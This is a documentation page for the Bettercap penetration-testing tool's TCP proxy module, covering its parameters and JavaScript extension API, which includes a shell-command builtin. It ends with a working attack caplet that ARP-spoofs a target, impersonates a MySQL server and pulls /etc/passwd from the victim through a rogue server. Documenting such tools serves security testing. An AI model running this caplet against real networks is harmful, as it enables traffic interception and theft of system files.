---
title: TCP proxy and JavaScript extensions (tcp.proxy)
description: Compare the Bettercap TCP proxy with application-level HTTP and HTTPS proxies and review support for JavaScript extensions.
sidebar:
  label: tcp.proxy
---

Bettercap’s **tcp.proxy** module processes TCP byte streams and supports JavaScript extensions.

If used together with a [spoofer](/modules/ethernet/spoofers/introduction/), all TCP traffic to a given address and port will be redirected to it and it will automatically handle port redirections as needed.

The optional `tcp.tunnel` parameter can be used to redirect the traffic from `tcp.address` to `tcp.tunnel.address`.

TCP represents a stream of bytes. Message boundaries depend on the application protocol.

See [HTTP message handling](/modules/ethernet/proxies/httpproxy/) and [JavaScript extensions](/usage/scripting/).

## How Tos

- [How to Intercept SSH and TCP Traffic](/how-to/network/intercept-ssh-tcp/)
- [How to Steal Files with a Rogue MySQL Server](/how-to/network/rogue-mysql-file-theft/)

## Commands

### `tcp.proxy on`

Start the TCP proxy.

### `tcp.proxy off`

Stop the TCP proxy.

## Parameters

| Parameter            | Default               | Description                                       |
| -------------------- | --------------------- | ------------------------------------------------- |
| `tcp.address`        |                       | **Mandatory** remote address of the TCP proxy.    |
| `tcp.port`           | `443`                 | TCP port to redirect when the proxy is activated. |
| `tcp.proxy.address`  | `<interface address>` | Address to bind the TCP proxy to.                 |
| `tcp.proxy.port`     | `8443`                | Port to bind the TCP proxy to.                    |
| `tcp.proxy.script`   |                       | Path of a proxy module script.                    |
| `tcp.tunnel.address` |                       | Address to redirect the TCP tunnel to (optional). |
| `tcp.tunnel.port`    |                       | Port to redirect the TCP tunnel to (optional)     |

## Modules

Each JavaScript extension must declare at least one of the functions below.

```js
// called when the script is loaded
function onLoad() {
  // ...
}

// called when data is available
// from: String, to: String, data: ByteArray
// return: ByteArray|int[]
function onData(from, to, data) {
  log(data) // 104 101 108 108 111
  log(String.fromCharCode.apply(null, data)) // "hello"
  // modify 1 byte of data
  data[0] = "a".charCodeAt()
  return data

  // return new array of int, only on bettercap >= 2.41.2
  new_payload = "world"
  function charToInt(value) { return value.charCodeAt() }
  new_data = new_payload.split("").map(charToInt) // [119,111,114,108,100]
  return new_data
}
```

Modules can change the `data` buffer and return it, signaling the proxy to override the original buffer.

## Builtin Functions

The JS interpreter is [limited to ES5](https://github.com/robertkrimen/otto?tab=readme-ov-file#caveat-emptor) (no for/of, typed arrays, classes... )

Modules can use the following builtin functions.

| Function                                    | Description                                                                   |
| ------------------------------------------- | ----------------------------------------------------------------------------- |
| `readDir("/path/")`                         | Return the contents of a directory as a string array.                         |
| `readFile("/path/to/file")`                 | Return the contents of a file as a string.                                    |
| `writeFile("/path/to/file", "hello world")` | Write the string `hello world` to a file, returns `null` or an error message. |
| `log_debug("message")`                      | Log a message in the interactive session (its level will be `DEBUG`).         |
| `log_info("message")`                       | Log a message in the interactive session (its level will be `INFO`).          |
| `log_warn("message")`                       | Log a message in the interactive session (its level will be `WARNING`).       |
| `log_error("message")`                      | Log a message in the interactive session (its level will be `ERROR`).         |
| `log_fatal("message")`                      | Log a message in the interactive session (its level will be `FATAL`).         |
| `log("message")`                            | Shortcut for `log_info("message")`.                                           |
| `btoa("message")`                           | Encode a message to base64.                                                   |
| `atob("bWVzc2FnZQ==")`                      | Decode a message from base64.                                                 |
| `gzipCompress("plaintext data")`            | Compress a string using gzip encoding.                                        |
| `gzipDecompress(")9�\+�I��+I�(QHI,I����")`  | Decompress a gzip encoded string.                                             |
| `env("iface.ipv4")`                         | Read a variable.                                                              |
| `env("foo", "bar")`                         | Set a variable.                                                               |
| `run("command")`                            | Execute a shell command and return the output as a string.                    |
| `fileExists("/path/to/file")`               | Return `true` if the file exists, otherwise `false`.                          |
| `loadJSON("/path/to/file.json")`            | Load and parse a JSON file, returns a JS object.                              |
| `saveJSON("/path/to/file.json", object)`    | Serialize and save a JS object as JSON to the specified file.                 |
| `saveToFile("/path.txt", "data")`           | Save raw string data to a file.                                               |
| `onEvent("event.tag", callback)`            | Register a JS callback for the given session event tag.                       |
| `removeEventListener("event.tag")`          | Remove a previously registered event listener for the given tag.              |
| `addSessionEvent("tag", data)`              | Trigger a session event from within the script with a custom tag and payload. |

## Examples

The [rogue-mysql-server.cap](https://github.com/bettercap/caplets/blob/master/rogue-mysql-server.cap) spoofs a single host.
It redirects MySQL traffic to a [rogue server](/modules/ethernet/servers/mysqlserver/):

```bash
# set the target for arp spoofing
set arp.spoof.targets 192.168.1.236

# bind rogue mysql server to localhost and
# set the file we want to read
set mysql.server.address 127.0.0.1
set mysql.server.port 3306
set mysql.server.infile /etc/passwd
mysql.server on

# set the ip from the mysql server we want to impersonate
set tcp.address 93.184.216.34
set tcp.port 3306

# set the ip from the rogue mysql server
set tcp.tunnel.address 127.0.0.1
set tcp.tunnel.port 3306

# go ^_^
tcp.proxy on
arp.spoof on
```
